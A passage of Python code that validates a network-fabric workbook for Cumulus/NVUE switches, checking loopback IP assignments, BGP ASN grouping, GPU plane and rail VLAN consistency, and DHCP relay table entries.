    """Return (kind, vrf) for a Loopbacks-sheet header.

    kind ∈ {'switch', 'lo', 'vrf', None}; vrf is one of _LOOPBACK_VRFS
    when kind == 'vrf', else None.
    """
    if header_text is None:
        return None, None
    key = str(header_text).strip().lower()
    if not key:
        return None, None
    if key in ('switch', 'switch name', 'hostname'):
        return 'switch', None
    if key in ('default', 'default (lo)', 'lo', 'lo_ip', 'underlay', 'loopback'):
        return 'lo', None
    if key in ('asn', 'as', 'bgp asn', 'bgp_asn', 'autonomous system', 'as number'):
        return 'asn', None
    for vrf in _LOOPBACK_VRFS:
        v = vrf.lower()
        if key == v or key == f'{v} vrf':
            return 'vrf', vrf
    if key == 'in-band':
        return 'vrf', 'INBAND'
    return None, None


def _subnet_contains(cidr, ip):
    """True if ip (string) is inside cidr (e.g. '10.0.0.0/24'). Best-effort,
    accepts plain ip or 'ip/mask'. Returns False on parse failure."""
    try:
        import ipaddress
        net = ipaddress.ip_network(cidr.strip(), strict=False)
        addr = ipaddress.ip_address(ip.split('/')[0].strip())
        return addr in net
    except Exception:
        return False


def loopbacks_asn_populated(wb):
    """True if the workbook's Loopbacks sheet has an ASN column with at least one
    populated value."""
    _name = loopbacks_sheet_name(wb)
    if not _name:
        return False
    ws = wb[_name]
    hr = next((r for r in range(1, min(ws.max_row + 1, 5))
               if str(ws.cell(r, 1).value or '').strip().lower().startswith('switch')), None)
    if not hr:
        return False
    acol = next((c for c in range(1, ws.max_column + 1)
                 if _classify_loopback_header_v(ws.cell(hr, c).value)[0] == 'asn'), None)
    if not acol:
        return False
    return any(ws.cell(r, acol).value not in (None, '')
               for r in range(hr + 1, ws.max_row + 1))


def _switch_roles_by_function(parsed_nodes):
    """hostname -> canonical role from each node's Function cell.

    Function is authoritative (issue #112, ADR-0057); a node with a blank
    Function is left out so callers fall back to its hostname.
    """
    roles = {}
    for n in (parsed_nodes or []):
        name, func = n.get('name'), str(n.get('function') or '').strip()
        if name and func:
            role = canonical_category(func, name)
            if role in CANONICAL_ROLES:
                roles[name] = role
    return roles


def validate_loopbacks(ws, parsed_nodes, parsed_vlans, settings, result):
    """Validate the optional Loopbacks sheet — per-switch / per-VRF overrides.

    Schema: Switch | Default | OOB | INBAND | EXIT | GPU | ASN. Missing cells
    fall back to the parser's computed defaults; the validator runs only when
    the sheet IS present. The optional ASN column sets a per-node BGP
    ASN; shared groups must stay uniform and every group distinct.

    Checks:
      - Header row has a 'Switch' column.
      - Unknown column headers are warned and ignored.
      - Every populated IP/CIDR parses as a valid IPv4 address.
      - Switch name cross-references the Nodes tab (warn on unknowns).
      - No two switches share the same Default or VRF loopback (error).
      - No loopback IP falls inside a VLAN subnet owned by a different
        VRF (error), and no GPU loopback falls inside a GPU rail subnet
        either — that used to be allowed because the parser generated it,
        and it is the collision this check now exists to catch.
      - Default IPs are warned if outside Settings.loopback_base (one
        warning per divergent /24; dual-plane archs intentionally
        diverge).
    """
    header_row = None
    for r in range(1, min(ws.max_row + 1, 5)):
        v = ws.cell(row=r, column=1).value
        if v and str(v).strip().lower().startswith('switch'):
            header_row = r
            break
    if header_row is None:
        result.error("Loopbacks", "Could not find a header row starting with 'Switch'")
        return

    col_switch = None
    col_lo = None
    col_asn = None
    vrf_cols = {}  # vrf -> col_idx
    for c in range(1, ws.max_column + 1):
        v = ws.cell(row=header_row, column=c).value
        if v is None:
            continue
        kind, vrf = _classify_loopback_header_v(v)
        if kind == 'switch':
            col_switch = c
        elif kind == 'lo':
            col_lo = c
        elif kind == 'asn':
            col_asn = c
        elif kind == 'vrf':
            vrf_cols[vrf] = c
        else:
            result.warn("Loopbacks",
                        f"Unknown column header '{v}' at column {c}; will be ignored. "
                        f"Known: Switch, Default, OOB, INBAND, EXIT, GPU.")

    if col_switch is None:
        result.error("Loopbacks", "Required 'Switch' column not found.")
        return

    # Source of truth: only the Name column from the Nodes tab. Adding
    # n['function'] here used to false-match canonical role strings
    # ('csl', 'core') as if they were hostnames — bug. Hostnames live in
    # the Name column.
    known_switch_names = {(n.get('name') or '').strip() for n in parsed_nodes if n.get('name')}

    # VLAN subnets paired with their VRF. A loopback for VRF X may live inside
    # a VLAN that's in VRF X, with GPU excluded — see the check below.
    vlan_subnets = []  # list of (name, subnet_cidr, vrf)
    for vl in (parsed_vlans or []):
        sub = (vl.get('subnet') or '').strip()
        if sub and '/' in sub:
            vlan_subnets.append((vl.get('name') or vl.get('id') or '?',
                                 sub,
                                 (vl.get('vrf') or '').strip().upper()))

    lb_base = None
    if settings and settings.get('loopback_base'):
        lb_base = f"{str(settings['loopback_base']).strip()}.0/24"

    unique_seen = {vrf: {} for vrf in _LOOPBACK_VRFS}    # ip -> [switches]
    lo_seen = {}                                          # ip -> [switches]
    lb_outside = {}  # divergent_subnet "x.y.z.0/24" -> [(switch, ip)]
    # L13/L15: track switch names seen so duplicate rows (which silently
    # overwrite earlier overrides) are caught.
    switch_rows_seen = {}  # sw_name -> first-row-number
    # L14: track per-switch IPs across VRFs to catch cross-VRF dup IPs.
    per_switch_ips = {}  # sw_name -> {ip: [vrfs]}
    # Per-switch explicit BGP ASN (optional column). Populated below;
    # group-consistency (equal-within / distinct-across) checked after the loop.
    sw_asn = {}          # sw_name -> int ASN (only rows with a valid value)

    for row in range(header_row + 1, ws.max_row + 1):
        sw = ws.cell(row=row, column=col_switch).value
        if not sw or not str(sw).strip():
            continue
        sw_name = str(sw).strip()
        if sw_name in switch_rows_seen:
            result.error("Loopbacks",
                         f"Row {row}: duplicate switch row '{sw_name}' (also on "
                         f"row {switch_rows_seen[sw_name]}). Parser silently uses "
                         f"the LAST row — earlier overrides (lo and other VRFs) "
                         f"get wiped out, even if the later row only populates "
                         f"some columns.")
            continue
        switch_rows_seen[sw_name] = row
        if known_switch_names and sw_name not in known_switch_names:
            # Upgraded from warn → error: a Loopbacks override against a
            # hostname that isn't on the Nodes tab does nothing at parse
            # time and is almost always a typo. Catch it before generate.
            result.error("Loopbacks",
                         f"Row {row}: switch '{sw_name}' is not listed in the Nodes tab. "
                         f"Add it to Nodes, or fix the hostname here.")

        if col_asn is not None:
            av = ws.cell(row=row, column=col_asn).value
            if av is not None and str(av).strip():
                # Reject floats with a fraction outright (silent truncation).
                if isinstance(av, float) and not av.is_integer():
                    result.error("Loopbacks",
                                 f"Row {row}, column 'ASN': '{av}' must be an "
                                 f"integer (fractional value hides a typo).")
                else:
                    try:
                        asn_i = int(av)
                        if asn_i < 1:
                            result.error("Loopbacks",
                                         f"Row {row}, column 'ASN': {asn_i} must be positive.")
                        elif asn_i > 0xFFFFFFFF:
                            result.error("Loopbacks",
                                         f"Row {row}, column 'ASN': {asn_i} exceeds "
                                         f"2^32-1 ({0xFFFFFFFF}); 4-byte ASN max.")
                        elif asn_i == 23456:
                            result.error("Loopbacks",
                                         f"Row {row}, column 'ASN': 23456 is reserved "
                                         f"(RFC 4893 4-byte transition). Choose another.")
                        else:
                            sw_asn[sw_name] = asn_i
                    except (TypeError, ValueError):
                        result.error("Loopbacks",
                                     f"Row {row}, column 'ASN': '{av}' is not an integer.")

        if col_lo is not None:
            v = ws.cell(row=row, column=col_lo).value
            if v is not None and str(v).strip():
                val = str(v).strip()
                ip = val.split('/')[0]
                # L05/L06: validate prefix length when supplied
                prefix_part = val.split('/', 1)[1] if '/' in val else None
                if prefix_part is not None:
                    try:
                        p = int(prefix_part)
                        if p < 1 or p > 32:
                            result.error("Loopbacks",
                                         f"Row {row}, column 'Default': prefix /{p} "
                                         f"out of range (must be 1-32; /32 standard "
                                         f"for loopback IPs).")
                    except ValueError:
                        result.error("Loopbacks",
                                     f"Row {row}, column 'Default': prefix "
                                     f"'{prefix_part}' is not an integer.")
                if not _is_valid_ip(ip):
                    result.error("Loopbacks",
                                 f"Row {row}, column 'Default': '{val}' is not a valid IPv4 address.")
                elif ip in ('0.0.0.0', '255.255.255.255') or ip.startswith('127.'):
                    # Reserved / loopback-class addresses produce broken NVUE
                    result.error("Loopbacks",
                                 f"Row {row}, column 'Default': '{val}' is a "
                                 f"reserved address (0.0.0.0, 127.x.y.z, or "
                                 f"broadcast) and produces broken NVUE config.")
                else:
                    lo_seen.setdefault(ip, []).append(sw_name)
                    per_switch_ips.setdefault(sw_name, {}).setdefault(ip, []).append('Default')
                    for vl_name, vl_sub, _vl_vrf in vlan_subnets:
                        if _subnet_contains(vl_sub, ip):
                            result.error("Loopbacks",
                                         f"Row {row}: '{sw_name}' Default={val} falls inside VLAN "
                                         f"'{vl_name}' subnet {vl_sub}.")
                    if lb_base and not _subnet_contains(lb_base, ip):
                        octets = ip.split('.')
                        sub24 = f"{octets[0]}.{octets[1]}.{octets[2]}.0/24"
                        lb_outside.setdefault(sub24, []).append((sw_name, val))

        for vrf, col in vrf_cols.items():
            v = ws.cell(row=row, column=col).value
            if v is None or not str(v).strip():
                continue
            val = str(v).strip()
            ip = val.split('/')[0]
            # L05/L06 (per-VRF column): validate prefix length when supplied
            prefix_part = val.split('/', 1)[1] if '/' in val else None
            if prefix_part is not None:
                try:
                    p = int(prefix_part)
                    if p < 1 or p > 32:
                        result.error("Loopbacks",
                                     f"Row {row}, column '{vrf}': prefix /{p} "
                                     f"out of range (must be 1-32).")
                except ValueError:
                    result.error("Loopbacks",
                                 f"Row {row}, column '{vrf}': prefix "
                                 f"'{prefix_part}' is not an integer.")
            if not _is_valid_ip(ip):
                result.error("Loopbacks",
                             f"Row {row}, column '{vrf}': '{val}' is not a valid IPv4 address.")
                continue
            unique_seen[vrf].setdefault(ip, []).append(sw_name)
            per_switch_ips.setdefault(sw_name, {}).setdefault(ip, []).append(vrf)
            for vl_name, vl_sub, vl_vrf in vlan_subnets:
                if not _subnet_contains(vl_sub, ip):
                    continue
                # Same-VRF is normally fine. GPU is the exception, and it used
                # to be the opposite exception: a GPU loopback inside a GPU
                # rail subnet was permitted because the parser generated
                # exactly that. It no longer does, and that address is now
                # unsafe — rail subnets carry per-switch SVIs from .2 and host
                # addresses from .50, so a pinned loopback there is a duplicate
                # waiting for the fabric to grow into it.
                if vrf == vl_vrf and vrf != 'GPU':
                    continue
                where = ("its own GPU rail subnet" if vrf == vl_vrf
                         else f"a subnet owned by a different VRF ({vl_vrf or '?'})")
                result.error("Loopbacks",
                             f"Row {row}: '{sw_name}' {vrf}={val} falls inside VLAN "
                             f"'{vl_name}' subnet {vl_sub} — {where}. Loopback IPs must "
                             f"come from the switch's loopback pool, never from a VLAN "
                             f"subnet; see docs/LOOPBACKS.md for the block map.")

    for ip, owners in lo_seen.items():
        if len(owners) > 1:
            result.error("Loopbacks",
                         f"Default loopback {ip} is assigned to multiple switches: "
                         f"{', '.join(owners)}.")

    for vrf, seen in unique_seen.items():
        for ip, owners in seen.items():
            if len(owners) > 1:
                result.error("Loopbacks",
                             f"{vrf} loopback {ip} is assigned to multiple switches: "
                             f"{', '.join(owners)}.")

    # Block conformance for E/W plane loopbacks. The duplicate checks above
    # only fire once two switches already share an IP; this catches the scale
    # *before* that, when a value merely sits in the wrong block. A plane that
    # pinned its gs spines at .5/.6 read as unique but was one added leaf away
    # from a collision, because .5 belongs to the leaf range. Warn rather than
    # error — the role is inferred from the hostname, and a deployment may
    # legitimately run its own address plan.
    _PLANE_SWITCH_RE = re.compile(r'^(gl|gsl|gs)-plane(\d+)-(\d+)$', re.IGNORECASE)
    _PLANE_BLOCK = {
        ('leaf', 'Default'):  'leaf',
        ('leaf', 'GPU'):      'leaf_gpu',
        ('spine', 'Default'): 'spine',
        ('spine', 'GPU'):     'spine_gpu',
    }
    for column, seen in (('Default', lo_seen), ('GPU', unique_seen.get('GPU', {}))):
        for ip, owners in sorted(seen.items()):
            for sw_name in owners:
                m = _PLANE_SWITCH_RE.match(str(sw_name).strip())
                if not m:
                    continue
                role = 'spine' if m.group(1).lower() == 'gs' else 'leaf'
                base, capacity = PLANE_LOOPBACK_BLOCKS[_PLANE_BLOCK[(role, column)]]
                index = int(m.group(3))
                try:
                    octet = int(str(ip).rsplit('.', 1)[1])
                except (IndexError, ValueError):
                    continue
                if index > capacity:
                    result.warn("Loopbacks",
                                f"'{sw_name}' index {index} exceeds the {role} loopback "
                                f"block capacity ({capacity}); the plane has outgrown its "
                                f"block.")
                elif octet != base + index:
                    result.warn("Loopbacks",
                                f"'{sw_name}' {column}={ip} is outside the {role} "
                                f"{column} loopback block (expected final octet "
                                f"{base + index}, range .{base + 1}-.{base + capacity}). "
                                f"Out-of-block values collide as the plane grows — see "
                                f"docs/LOOPBACKS.md.")

    # Dual-plane switches deliberately sit outside the global loopback_base:
    # gsl-planeN-* and csl-* (R4-15), and the E/W plane switches gl/gs-planeN-*
    # inside their own plane block 10.N.1.0/24 (the parser's plane loopback
    # plan; block conformance is checked above). Only the rest is worth a
    # warning — a plane switch in another plane's block still gets one.
    _DUAL_PLANE_RE = re.compile(r'^(gsl-plane[12]|csl)-', re.IGNORECASE)

    _lb_roles = _switch_roles_by_function(parsed_nodes)
    _ROLE_PLANE_RE = re.compile(r'^(gl|gsl|gs)-plane(\d+)$')

    def _expected_outside(sw, sub24):
        role = _lb_roles.get(sw)
        if role is None:  # blank Function: legacy hostname fallback
            if _DUAL_PLANE_RE.match(sw):
                return True
            m = _PLANE_SWITCH_RE.match(sw)
            return bool(m) and sub24 == f"10.{int(m.group(2))}.1.0/24"
        if role == 'csl' or role.startswith('gsl-plane'):
            return True
        m = _ROLE_PLANE_RE.match(role)
        return bool(m) and sub24 == f"10.{int(m.group(2))}.1.0/24"

    for sub24, entries in lb_outside.items():
        entries = [(sw, ip) for sw, ip in entries if not _expected_outside(sw, sub24)]
        if not entries:
            continue
        sw_list = ', '.join(sw for sw, _ in entries)
        result.warn("Loopbacks",
                    f"{len(entries)} switch(es) have Default loopbacks in {sub24}, outside "
                    f"Settings.loopback_base subnet {lb_base}: {sw_list}. (Dual-plane "
                    f"gl/gs-planeN switches in their own 10.N.1.0/24 block and gsl-planeN/csl "
                    f"switches are exempt; these are not.)")

    # L14: cross-VRF dup IP on same switch. The same IP used in OOB and
    # INBAND columns on one row would be silently accepted today —
    # operator likely meant to use different IPs but copy-pasted.
    for sw_name, ip_to_vrfs in per_switch_ips.items():
        for ip, vrfs in ip_to_vrfs.items():
            if len(vrfs) > 1:
                result.error("Loopbacks",
                             f"Switch '{sw_name}': IP {ip} used in multiple "
                             f"columns ({', '.join(vrfs)}). Each loopback per "
                             f"switch must be unique across columns — duplicates "
                             f"silently collide at apply time.")

    # BGP ASN group-consistency. All sessions are unnumbered
    # (remote-as internal ⟹ equal, external ⟹ differ), so overrides must keep
    # shared groups uniform (equal-within) and every group distinct
    # (distinct-across). Only runs when the optional ASN column is populated.
    ns_raw = (settings or {}).get('ns_tiers', (settings or {}).get('tiers', 1)) or 1
    if col_asn is not None and sw_asn and _is_whole_number(ns_raw):
        ns_tiers = int(ns_raw)
        all_switch_names = [n.get('name') for n in (parsed_nodes or []) if n.get('name')]
        switch_roles = _switch_roles_by_function(parsed_nodes)
        claimed = {}  # asn_value -> the group (list of names) that first claimed it
        for grp in asn_alloc.partition_asn_groups(all_switch_names, ns_tiers,
                                                  roles=switch_roles):
            explicit = {name: sw_asn[name] for name in grp if name in sw_asn}
            if not explicit:
                continue
            distinct_vals = set(explicit.values())
            if len(grp) > 1 and len(distinct_vals) > 1:
                detail = ', '.join(f"{n}={a}" for n, a in sorted(explicit.items()))
                result.error("Loopbacks",
                             f"Switches {sorted(grp)} must share ONE BGP ASN "
                             f"(iBGP / shared plane), but the ASN column splits them: "
                             f"{detail}. Give every member the same ASN, or none.")
                continue  # a split group can't meaningfully take part in distinct-across
            if len(grp) > 1 and len(explicit) < len(grp):
                missing = sorted(set(grp) - set(explicit))
                result.warn("Loopbacks",
                            f"Switches {sorted(grp)} share one ASN, but only "
                            f"{sorted(explicit)} set it explicitly; {missing} fall back "
                            f"to the derived value. Set all or none to avoid a split.")
            grp_asn = next(iter(distinct_vals))
            if grp_asn in claimed and claimed[grp_asn] != grp:
                result.error("Loopbacks",
                             f"BGP ASN {grp_asn} is used by two distinct switch groups: "
                             f"{sorted(claimed[grp_asn])} and {sorted(grp)}. eBGP peers "
                             f"must have distinct ASNs — give each group a unique ASN.")
            else:
                claimed[grp_asn] = grp


def _is_whole_number(value):
    """True for an int, a whole-valued float, or text that int() accepts."""
    if isinstance(value, bool):
        return False
    if isinstance(value, (int, float)):
        return value == int(value)
    try:
        int(str(value).strip())
    except ValueError:
        return False
    return True


def validate_tiers_consistency(settings, roles_present):
    """ns_tiers/ew_tiers must match the spine roles actually declared.

    settings: dict of Settings values. roles_present: set of canonical role
    strings present among switches. Falls back to a legacy single `tiers`.
    Returns a list of error strings (empty = consistent).
    """
    errs = []
    ns = int(settings.get("ns_tiers", settings.get("tiers", 1)) or 1)
    declared_ew = settings.get("ew_tiers", settings.get("tiers", 1))
    ew = int(declared_ew) if declared_ew not in (None, "") else 1
    has_cs = "cs" in roles_present
    has_gs = bool({"gs-plane1", "gs-plane2"} & set(roles_present))
    if ns == 2 and not has_cs:
        errs.append("ns_tiers=2 but no compute spine (cs) is declared")
    if ns == 1 and has_cs:
        errs.append("ns_tiers=1 but a compute spine (cs) is declared")
    if ew == 2 and not has_gs:
        errs.append("ew_tiers=2 but no GPU spine (gs) is declared")
    if ew == 1 and has_gs:
        errs.append("ew_tiers=1 but a GPU spine (gs) is declared")
    return errs


def validate_plane_consistency(wb, parsed_vlans, result):
    """Verify Wire Map plane references match gpu_plane<N> VLAN rows.

    Three checks:
      1. Wire Map references a plane the VLANs sheet doesn't define -> error.
      2. VLANs defines a plane the Wire Map doesn't use -> warn.
      3. NIC count on a plane exceeds the plane's subnet capacity -> error.

    `planes_in_wm` comes from switch hostnames and is therefore PHYSICAL and
    one-based (`gsl-plane2-*` -> `plane2`). VLAN row names carry the
    workbook's LOGICAL index, zero-based under ADR-0044. Both sides are
    normalized to the physical plane here — using the parser's own
    `gpu_index_origin`/`physical_gpu_plane`, so validation cannot disagree
    with what the parser will build — before they are compared.
    """
    planes_in_wm, nic_count = _planes_referenced_in_wire_map(wb)

    index_origin = gpu_index_origin(v.get('name') for v in parsed_vlans)

    def _physical(logical_plane):
        return f'plane{physical_gpu_plane(logical_plane, index_origin)}'

    planes_in_vlans = {}
    rail_vlans = {}
    rail_plane_vlans = {}
    for v in parsed_vlans:
        name = v.get('name') or ''
        m = _PLANE_VLAN_NAME_RE.match(name)
        if m:
            planes_in_vlans[_physical(int(m.group(1)))] = v
            continue
        # Single-plane per-rail mode: gpu_rail<R> rows replace the aggregate
        # GPU plane VLAN row, but still satisfy plane1 switch references.
        m_r = _RAIL_VLAN_NAME_RE.match(name)
        if m_r:
            rail_vlans[int(m_r.group(1))] = v
            continue
        # Per-rail-per-plane mode: gpu_rail<R>_plane<P> rows also satisfy
        # the plane reference (the operator is using the new naming).
        # rail_plane_vlans keeps LOGICAL keys because its only consumer
        # compares it with Wire Map *profile* names, which use the same
        # origin; only the plane-vs-hostname comparison is translated.
        m_rp = _RAIL_PLANE_VLAN_NAME_RE.match(name)
        if m_rp:
            rail = int(m_rp.group(1))
            logical_plane = int(m_rp.group(2))
            rail_plane_vlans[(f'plane{logical_plane}', rail)] = v
            planes_in_vlans.setdefault(_physical(logical_plane), v)

    if planes_in_wm == {'plane1'} and rail_vlans:
        planes_in_vlans.setdefault('plane1', next(iter(rail_vlans.values())))

    if not planes_in_wm and not planes_in_vlans:
        return  # single-plane arch, nothing to check

    # Diagnostics name the row the operator must actually type, i.e. the
    # LOGICAL name for this workbook's origin: physical plane 2 is
    # 'gpu_plane1' on an ADR-0044 sheet and 'gpu_plane2' on a legacy one.
    def _row_name(physical_plane_key):
        physical = int(physical_plane_key.removeprefix('plane'))
        return f"gpu_plane{logical_gpu_plane(physical, index_origin)}"

    missing = planes_in_wm - set(planes_in_vlans)
    for plane in sorted(missing):
        result.error("Plane consistency",
                     f"Wire Map references {plane} switches but VLANs & Profiles "
                     f"has no '{_row_name(plane)}' row. Add a VLAN row named "
                     f"'{_row_name(plane)}' with the plane's subnet.")

    orphan = set(planes_in_vlans) - planes_in_wm
    for plane in sorted(orphan):
        result.warn("Plane consistency",
                    f"VLANs & Profiles defines '{_row_name(plane)}' but no Wire "
                    f"Map switch hostname contains '-{plane}-'.")

    if rail_plane_vlans:
        rail_plane_count = _rail_planes_referenced_in_wire_map(wb)
        for (plane, rail), needed in sorted(rail_plane_count.items()):
            vlan = rail_plane_vlans.get((plane, rail))
            if vlan is None:
                result.error("Plane consistency",
                             f"Wire Map references GPU Rail {rail} {plane} "
                             f"but VLANs & Profiles has no "
                             f"'gpu_rail{rail}_{plane}' row.")
                continue
            if not vlan.get('network'):
                continue
            capacity = vlan['network'].num_addresses - 2
            if needed > capacity:
                result.error("Plane consistency",
                             f"GPU Rail {rail} {plane} subnet {vlan['network']} "
                             f"has {capacity} usable IPs but Wire Map needs {needed}.")
        return

    if rail_vlans and planes_in_wm <= {'plane1'}:
        rail_count = _rails_referenced_in_wire_map(wb)
        for rail, needed in sorted(rail_count.items()):
            vlan = rail_vlans.get(rail)
            if vlan is None:
                result.error("Plane consistency",
                             f"Wire Map references GPU Rail {rail} but VLANs & "
                             f"Profiles has no 'gpu_rail{rail}' row.")
                continue
            if not vlan.get('network'):
                continue
            capacity = vlan['network'].num_addresses - 2
            if needed > capacity:
                result.error("Plane consistency",
                             f"GPU Rail {rail} subnet {vlan['network']} has "
                             f"{capacity} usable IPs but Wire Map needs {needed}.")
        return

    for plane, vlan in planes_in_vlans.items():
        if not vlan.get('network'):
            continue
        capacity = vlan['network'].num_addresses - 2
        needed = nic_count.get(plane, 0)
        if needed > capacity:
            result.error("Plane consistency",
                         f"{plane} subnet {vlan['network']} has {capacity} usable "
                         f"IPs but Wire Map needs {needed}.")


def validate_cross_sheet_ports(wm_ports, air_ports, result):
    """Check for port conflicts between Wire Map and Air_Only sheets."""
    for key in air_ports:
        if key in wm_ports:
            sw_role, sw_port = key
            wm_detail = "; ".join(f"row {r} ({sys})" for r, sys in wm_ports[key])
            air_detail = "; ".join(f"row {r} ({sys})" for r, sys in air_ports[key])
            result.warn("Cross-sheet", f"Port {sw_role} {sw_port} defined in both Wire Map ({wm_detail}) and Air_Only ({air_detail}) — Air_Only takes priority")


_INTERFACE_NAME_PATTERN = re.compile(
    r'^(?:'
    r'swp\d+(?:s\d+)?'      # swpN or swpNsM
    r'|vlan\d+(?:_l3)?'     # vlanN or vlanN_l3
    r'|bond\d+'             # bondN
    r')$'
)


def _is_valid_interface_name(name):
    """True if name is a syntactically valid Cumulus L3 interface."""
    return bool(_INTERFACE_NAME_PATTERN.match(name))


# VRFs that may host a DHCP server (= where the relay daemon runs).
# Extend with STORAGE if/when that VRF is split out.
_VALID_RELAY_DAEMON_VRFS = {'OOB', 'EXIT', 'INBAND'}

# VRFs that may NOT have client VLANs (VLAN row's own VRF restrictions).
# GPU: per ERA architecture principles, GPU traffic does not transit
#      a DHCP relay path.
# EXIT: transit/server VRF, not a client VRF.
# default: BGP underlay, no service hosts.
_FORBIDDEN_CLIENT_VRFS = {'GPU', 'EXIT', 'DEFAULT', ''}


def _build_vlan_id_set(parsed_vlans):
    """Return set of integer VLAN IDs from parsed VLAN rows (for
    cross-checking upstream-interface vlanNNN references)."""
    ids = set()
    for v in parsed_vlans:
        try:
            ids.add(int(v.get('id') or 0))
        except (TypeError, ValueError):
            pass
    return ids


def validate_dhcp_relay(ws, parsed_vlans, result):
    """Validate the DHCP Relay table on the VLANs & Profiles sheet
    and the per-VLAN 'DHCP Relay Client' column.

    Rules:
      1. DHCP Relay table: one row per VRF, valid IPv4 servers, allowed
         VRFs only, Upstream Interface required + syntactically valid.
      2. VLANs with DHCP Relay Client != No/blank must:
         - not live in a forbidden client VRF (GPU/EXIT/default)
         - reference a VRF that has a row in the DHCP Relay table
    """
    # --- Parse the DHCP Relay table ---
    table = []
    header_row = None
    for row in range(1, ws.max_row + 1):
        val = _cell(ws, row, 1)
        if val and str(val).strip() == 'DHCP Relay':
            header_row = row
            break

    if header_row is not None:
        # Don't terminate on first blank — operators sometimes leave a
        # blank row between entries. Walk to end of sheet (or until a
        # named section), and treat blank+populated patterns carefully:
        # if ANY of cols 1-3 are populated, treat as a (possibly partial)
        # data row and validate it.
        consecutive_blanks = 0
        for row in range(header_row + 2, ws.max_row + 1):
            ip_cell = _cell(ws, row, 1)
            vrf_cell = _cell(ws, row, 2)
            up_cell = _cell(ws, row, 3)

            ip_str = str(ip_cell).strip() if ip_cell else ''
            vrf_str = str(vrf_cell or '').strip()
            up_str = str(up_cell or '').strip()

            # End of section: next named section marker in col 1
            if ip_str in ('VRFs', 'Port Profiles', 'VLANs'):
                break

            # Truly empty row (all 3 cells blank) — count, terminate
            # after enough consecutive blanks to feel confident it's the
            # end of the table rather than an operator gap.
            if not ip_str and not vrf_str and not up_str:
                consecutive_blanks += 1
                if consecutive_blanks >= 3:
                    break
                continue
            consecutive_blanks = 0

            # At least one cell populated → treat as a data row.
            table.append({
                'row': row,
                'server_ip_raw': ip_str,
                'vrf': vrf_str.upper(),
                'upstream_interface': up_str,
            })

    # --- Validate table rows ---
    seen_vrfs = set()
    relay_vrfs = set()
    for entry in table:
        row = entry['row']
        vrf = entry['vrf']
        upstream = entry['upstream_interface']

        # VRF presence & allowed values
        if not vrf:
            result.error("VLANs & Profiles",
                         f"DHCP Relay table row {row}: VRF is required.")
            continue
        if vrf not in _VALID_RELAY_DAEMON_VRFS:
            result.error("VLANs & Profiles",
                         f"DHCP Relay table row {row}: VRF '{vrf}' not allowed "
                         f"as a relay daemon VRF. Allowed: {sorted(_VALID_RELAY_DAEMON_VRFS)}.")
            continue

        # Duplicate VRF rows
        if vrf in seen_vrfs:
            result.error("VLANs & Profiles",
                         f"DHCP Relay table row {row}: duplicate VRF '{vrf}'. "
                         f"One row per VRF; combine servers into a comma-list "
                         f"in the Server IP column.")
            continue
        seen_vrfs.add(vrf)
        relay_vrfs.add(vrf)

        # Server IPs valid IPv4
        servers = [s.strip() for s in entry['server_ip_raw'].split(',') if s.strip()]
        if not servers:
            result.error("VLANs & Profiles",
                         f"DHCP Relay table row {row}: Server IP is required "
                         f"(comma-separated for multiple servers).")
        for ip in servers:
            if not _is_valid_ip(ip):
                result.error("VLANs & Profiles",
                             f"DHCP Relay table row {row}: '{ip}' is not a "
                             f"valid IPv4 address.")

        # Upstream Interface required + syntactically valid.
        # Comma-list permitted: NVUE supports multiple upstream-interface
        # entries per server-group (per the deck, slide 16).
        # Build the set of declared VLAN IDs once for cross-checking
        # upstream-interface `vlanNNN[_l3]` references against the actual
        # VLAN rows. Catches typos like `vlan99999`.
        declared_vlan_ids = _build_vlan_id_set(parsed_vlans)

        if not upstream:
            result.error("VLANs & Profiles",
                         f"DHCP Relay table row {row}: Upstream Interface is "
                         f"required (e.g., vlan200, vlan3004_l3, swp61s0, bond1; "
                         f"comma-separate for multiple).")
        else:
            upstream_list = [u.strip() for u in upstream.split(',') if u.strip()]
            for iface in upstream_list:
                if not _is_valid_interface_name(iface):
                    result.error("VLANs & Profiles",
                                 f"DHCP Relay table row {row}: '{iface}' is not "
                                 f"a valid Cumulus interface name. Expected "
                                 f"swpN[sM], vlanN[_l3], or bondN.")
                    continue
                # Cross-check `vlanNNN` and `vlanNNN_l3` references
                # against actual VLAN rows. `_l3` stub SVIs derive from
                # the VRF section (parser builds them at vlan{vrf_vlan}_l3)
                # so we accept anything matching a declared VLAN's L3 sub-
                # SVI naming. For non-_l3 form, must match a declared VLAN.
                m_vlan = re.match(r'^vlan(\d+)(_l3)?$', iface, re.IGNORECASE)
                if m_vlan:
                    vid = int(m_vlan.group(1))
                    is_l3_stub = bool(m_vlan.group(2))
                    if not is_l3_stub and vid not in declared_vlan_ids:
                        result.error("VLANs & Profiles",
                                     f"DHCP Relay table row {row}: Upstream "
                                     f"interface '{iface}' references VLAN {vid} "
                                     f"which is not defined in the VLANs section.")
                # `swp` port-bound check (>= 65 already caught in Wire Map
                # validator, but the DHCP relay table doesn't go through
                # that path — re-check here for safety).
                m_swp = re.match(r'^swp(\d+)', iface, re.IGNORECASE)
                if m_swp and int(m_swp.group(1)) > 64:
                    result.error("VLANs & Profiles",
                                 f"DHCP Relay table row {row}: Upstream "
                                 f"interface '{iface}' has port number > 64 "
                                 f"(no Cumulus model in this lineup exceeds 64 "
                                 f"base ports). Likely a typo.")

    # --- Validate per-VLAN DHCP Relay Client values ---
    for v in parsed_vlans:
        client = v.get('dhcp_relay_client', '').strip()
        if not client or client.lower() == 'no':
            continue

        vlan_vrf = (v.get('vrf') or '').strip().upper()
        if vlan_vrf in _FORBIDDEN_CLIENT_VRFS:
            result.error("VLANs & Profiles",
                         f"VLAN {v['id']} '{v['name']}' (row {v['row']}) is in "
                         f"{vlan_vrf or 'unset'} VRF and cannot have DHCP Relay "
                         f"Client set ('{client}'). Set DHCP Relay Client = No.")
            continue

        targets = [c.strip().upper() for c in client.split(',') if c.strip()]
        for target in targets:
            if target.lower() == 'no':
                continue
            # Catch forbidden client targets up front (better message than
            # the generic "no row exists" downstream)
            if target in {'DEFAULT', 'GPU'}:
                result.error("VLANs & Profiles",
                             f"VLAN {v['id']} '{v['name']}' (row {v['row']}): "
                             f"DHCP Relay Client = '{target}' is not allowed. "
                             f"'{target}' is reserved (default = BGP underlay, "
                             f"GPU = isolated by ERA architecture principles). "
                             f"Allowed values: OOB, EXIT, INBAND.")
                continue
            if target not in relay_vrfs:
                result.error("VLANs & Profiles",
                             f"VLAN {v['id']} '{v['name']}' (row {v['row']}): "
                             f"DHCP Relay Client = '{target}' but no DHCP Relay "
                             f"table row exists for VRF '{target}'. Add a row "
                             f"to the DHCP Relay table or set DHCP Relay Client = No.")
                continue
